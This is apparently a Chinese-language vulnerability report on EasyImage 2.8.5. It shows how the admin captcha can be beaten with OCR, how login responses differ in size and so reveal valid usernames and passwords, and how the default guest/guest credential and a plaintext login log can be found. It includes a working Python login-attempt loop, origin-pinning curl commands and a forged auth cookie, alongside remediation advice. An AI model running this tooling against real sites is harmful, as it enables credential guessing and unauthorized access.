# EasyImage 2.8.5 后台登录图形验证码可程序化绕过 + 无失败锁定/频控 → 用户名/口令双向 oracle

## 0. 适用与前置

- 产品：EasyImage / EasyImages2.0（PHP 简单图床，常见 openresty 前置）。后台入口 `GET /admin/index.php`，图形码 `GET /app/captcha.php`。
- 影响版本：2.8.5 实测（≤ 2.8.7 同源逻辑；具体以 `app/function.php` 的 `_login()` 实现为准）。
- 前置：目标 443 可达，**零账号零 Cookie**，python3 + requests + ddddocr。
- **必须直连源站**：`--resolve <host>:443:<origin_ip>` + `-k`（证书 CN 常与域名不匹配）。python 侧 `s = requests.Session(); s.trust_env = False; s.proxies = {}`，并把 `<host>` 的解析钉到 `<origin_ip>`（/etc/hosts 或 socket.getaddrinfo 补丁），否则平台 mitm / 本地代理对该类域名 TLS 握手 EOF，得到 `code=000` 的**全阴性假结论**。
- 公网 CDN 面与真实源站要分开打：CDN 面 body 会被边缘注入放大（本例 14907 → 15555B），**字节长基线必须在源站上取**；源站用于口令/频控判定（不受 CF 频控）。
- 登录表单三字段：`user` / `password` / `code`。其中 `password` 是**客户端先 SHA256 再提交的 hex**（页面引用 `/public/static/crypto/SHA256.js`）——提交明文口令会恒回「密码错误」，这是最常见的误判来源。
- 验证码与会话绑定：必须**同一个 PHPSESSID** 先 GET captcha 再 POST login；每次提交后重新 GET 取新图。

## 1. 入口与基线（先取准，用于后面比字节长）

```bash
H=<host>; IP=<origin_ip>
curl -sS -k -4 --noproxy '*' --resolve $H:443:$IP \
     -D hdr.txt -o ei_admin.html https://$H/admin/index.php
# 期望 HTTP/2 200 + content-length 固定（本例 14907）+ 表单含 name="user"/"password"/"code"
grep -oiE 'EasyImage[^<]{0,20}' ei_admin.html | sort -u   # 版本在 console.log 彩蛋里
```

## 2. 核心判据：验证码不是服务端防线

同一个 session 内循环：`GET /app/captcha.php` → ddddocr 识别 → `POST /admin/index.php`。

```python
import hashlib, requests, ddddocr

H, IP = "<host>", "<origin_ip>"
s = requests.Session()
s.trust_env = False
s.proxies = {}
s.headers["Referer"] = f"https://{H}/admin/index.php"
ocr = ddddocr.DdddOcr(show_ad=False)

def attempt(user: str, cleartext_pw: str):
    img = s.get(f"https://{H}/app/captcha.php", verify=False, timeout=15).content
    code = ocr.classification(img)
    r = s.post(f"https://{H}/admin/index.php", verify=False, timeout=15,
               allow_redirects=False,
               data={
                   "user": user,
                   "password": hashlib.sha256(cleartext_pw.encode()).hexdigest(),  # 必须 sha256 hex
                   "code": code,
               })
    return r.status_code, len(r.content), r.text
```

判据（三条同时成立即证明验证码可绕过）：

1. `GET /app/captcha.php` 只要带同 PHPSESSID + Referer 就返回 `200 image/png`（匿名可取）；
2. 识别错误时 `POST /admin/index.php` 回 `200` + 固定体积（本例 10367）并 `Messager("验证码错误!")`，**响应里没有 429、没有 Set-Cookie 轮换会话、没有失败计数**；
3. 同一会话立刻重新 GET 新验证码后继续提交，行为与第一次完全一致；连续数十至上百发串行均不出现 429/锁定/账号封禁（本例约 140 发，其中 43 发真正进入口令比对，零封禁）。

**失败分支要能识别出来**：如果每次都是「验证码错误!」，说明要么没复用 PHPSESSID，要么 OCR 未命中且没有重取循环；这**不是**「验证码挡住了」的结论，只是没进到口令比对分支。

## 3. 三态文案 = 用户名与口令的双向 oracle

在本实例（源站、content-length 稳定）实测：

| 提交 | 响应 | 含义 |
|---|---|---|
| `user=<不存在账号>`，任意 sha256 | `200` / 15123B / `Messager("账号不存在")` | 用户名不存在 |
| `user=<存在账号>`，sha256(错口令) | `200` / 15120B / `Messager("密码错误")` | 账号存在、口令错 |
| `user=guest`，sha256("guest") | `200` / 15128B / `Messager("guest账号已过期")` | 口令正确，但账号 expired |
| 任意 user，验证码错 | `200` / 10367B / `Messager("验证码错误!")` | 未进入口令比对，重取 |

要点：

- 「账号不存在」（15123B）与「密码错误」（15120B）**字节长不同**，可直接区分 → 用户名 oracle；确认真实用户名后再定向验证口令 → 口令 oracle。
- 响应头 `refresh` 恒为 `2;`，失败分支**不下发 Set-Cookie**；成功才会换 cookie（本实例因 expired 始终没有会话）。
- 换实例必须先自校准这三种文案的字节长（内容相同但页面模板/版本差异会导致体积略有出入），不要硬套 15120/15123。

## 4. 默认 guest 口令未改的判定（离线源码比对，可复现）

上游 v2.8.5 的 `config/config.guest.php` 出厂配置里：

```php
$guestConfig['guest']['password'] = '84983c60f7daadc1cb8698621f802c0d9f9a3c3c295c810748fb048115c186ec';
$guestConfig['guest']['expired']  = 1765301956;   // 2025-12-09 UTC
```

本地核对：

```bash
printf 'guest' | sha256sum
# 84983c60f7daadc1cb8698621f802c0d9f9a3c3c295c810748fb048115c186ec  ← 与出厂值逐字一致
```

而 `app/function.php` 的 `_login()` 里「账号已过期」文案**只可能**由
`$password === $guestConfig[$user]['password'] && $guestConfig[$user]['expired'] < time()`
这一条分支产生。因此收到「guest账号已过期」而不是「密码错误」，等价于：

- 目标 `/config/config.guest.php` **仍是出厂配置**（没有改口令）；
- `guest/guest` 口令**正确**；
- 仅因默认 `expired`（2025-12-09）已过而未下发会话。

辅助判据（排除巧合）：本轮 29 组候选口令中**仅** `guest/guest` 命中「账号已过期」，其余 28 组全部「密码错误」。

## 5. cookie 分支独立复验（不依赖登录表单）

```bash
curl -sS -k -4 --noproxy '*' --resolve $H:443:$IP \
  -H 'Cookie: auth=["guest","84983c60f7daadc1cb8698621f802c0d9f9a3c3c295c810748fb048115c186ec"]' \
  https://$H/index.php
# 期望 Messager("guest账号已过期")

curl -sS -k -4 --noproxy '*' --resolve $H:443:$IP \
  -H 'Cookie: auth=["guest","84983c60f7daadc1cb8698621f802c0d9f9a3c3c295c810748fb048115c186ec"]' \
  https://$H/app/upload.php
# 期望 {"result":"failed","code":401,"message":"本站已开启登陆上传,您尚未登陆"}
```

同结论（过期账号拿不到上传能力）从两条独立路径复现，可排除「表单层特例」。

## 6. 附带高价值支路：明文登录日志文件真实存在

```bash
curl -sS -k -4 --noproxy '*' --resolve $H:443:$IP -o /dev/null \
  -w '%{http_code} %{size_download}\n' 'https://$H/admin/logs/login/2026-11-logs.php'
# 本例：200 0
# 对照：/config/config.php.bak|.old|.swp|config.php~|.save|.txt|.zip|config.default.php → 全 153B nginx 404
```

按源码 `write_login_log()`，该文件首行是 `<?php /** 登录日志 */ exit; ?>`，其后以 `htmlentities` **明文**追加「日期 IP 账号: $user 密码: $pass 提示」。`200 + 0B` 证明：文件存在、被 PHP 正常执行、内容被首行 `exit` 截断。

→ 一旦拿到任一文件读取原语（同类产品常见：`app/del.php` 的 hash 权限缺陷 CVE-2026-116223、tinyfilemanager、后台文件管理），该文件即是**全部登录尝试的明文账号口令清单**，可直接换取真实管理凭据。本条不主张已取到内容。

## 7. 常见失败原因（按概率排序）

1. **走了代理/没钉源站**：TLS EOF → `code=000` 全阴性。必须 `--noproxy '*'` + `--resolve`；python 用 `trust_env=False` + `proxies={}`。
2. **没复用 PHPSESSID**：验证码与会话绑定，每次新会话提交必然「验证码错误!」→ 误判「验证码有效，打不动」。
3. **提交明文口令**：必须 `sha256hex`，否则恒「密码错误」，会把「默认口令未改」误判成「口令已改」。
4. **没做 OCR 重取循环**：ddddocr 首次加载/低对比度图会识别错，单发命中率不够。做法是识别错就重新 GET 取新图再来（本例最多 6 轮把 43/95 压进真实比对分支）。
5. **用 CDN 面取字节长基线**：边缘注入会改变体积，三态区分失效；基线必须在源站取。
6. **只比对文案不比对字节长**：「账号不存在」与「密码错误」文案不同但页面同模板，需用 (status, length, 关键字) 三元组判定，避免模板变化导致误判。
7. **实例已改配**：若 `guest` 口令被改 → 回「密码错误」；若 `expired` 被改成未来时间 → **直接下发会话**，此时已升级为「后台管理权限」，应另立条目（本条只覆盖认证控制失效与凭据可用性）。
8. **版本高于 2.8.7**：`_login()` 可能已加失败计数/锁定，需重新验证；更高版本不要套用本条结论。

## 8. 影响与定级边界

成立部分：

1. **反自动化控制失效**：任何人都能离线 OCR 后无限次尝试该后台口令；无失败锁定、无 IP 频控、无验证码次数上限。唯一成本是识别精度，不是服务端防线。
2. **用户名 + 口令双向 oracle**：「账号不存在 / 密码错误」字节长可分 → 先枚举真实用户名，再定向试口令。
3. **沿用了上游默认配置**：`guest/guest` 未改，只因默认 `expired`（2025-12-09）过期而未获会话。若该实例的 `config.guest.php` 被任何写配置能力（后台设置页 / cache_write）改动 `expired`，即可直接登录并落到图床上传写入面。
4. 附带：明文登录日志文件存在且可执行，只差一个文件读取原语即可拿到明文口令清单。

不成立部分（本条明确不主张）：未取得任何后台会话、未上传文件、未读取业务数据 → 定 **medium**（认证防线失效 + 凭据可用性），不是 high。

## 9. 证伪条件

- 连续数十发后出现 429 / 锁定 / 账号封禁 → 频控存在（本轮 140 发全无）。
- `user=guest` + `sha256("guest")` 回「密码错误」而非「账号已过期」→ 默认口令未沿用。
- 「账号不存在」与「密码错误」字节长相同 → 用户名 oracle 不成立（本例 15123 vs 15120）。
- `/admin/logs/login/<YYYY-MM>-logs.php` 返回 404 或 153B nginx 页 → 日志文件不存在（本例 200/0B）。

## 10. 修复建议

- 后台入口加 IP 白名单 / Basic Auth 前置，不要匿名可达。
- 验证码一旦识别错误即销毁会话并要求重新建立会话；增加账号级 + IP 级失败计数与指数退避锁定。
- 登录失败文案统一（不区分账号不存在/密码错误），响应体积与状态码对齐。
- 立即修改 `config.guest.php` 的默认口令与 `expired`；生产环境直接关闭 guest 账号。
- 迁移或删除 `/admin/logs/login/*.php` 明文口令日志，改为哈希/脱敏并移出 web 根。

## 11. 边界声明

全程只读：未取得会话、未上传文件、未修改配置、未删除数据。口令尝试严格限于常见弱凭据组合与生态词（单入口约 140 发，其中真实口令比对 43 发，串行 ≥1.2s，无并发、无字典、不重试已判定口令）。验证码重取按「不计入口令尝试」的机制设计，仅用于让每发真实进入口令比对分支。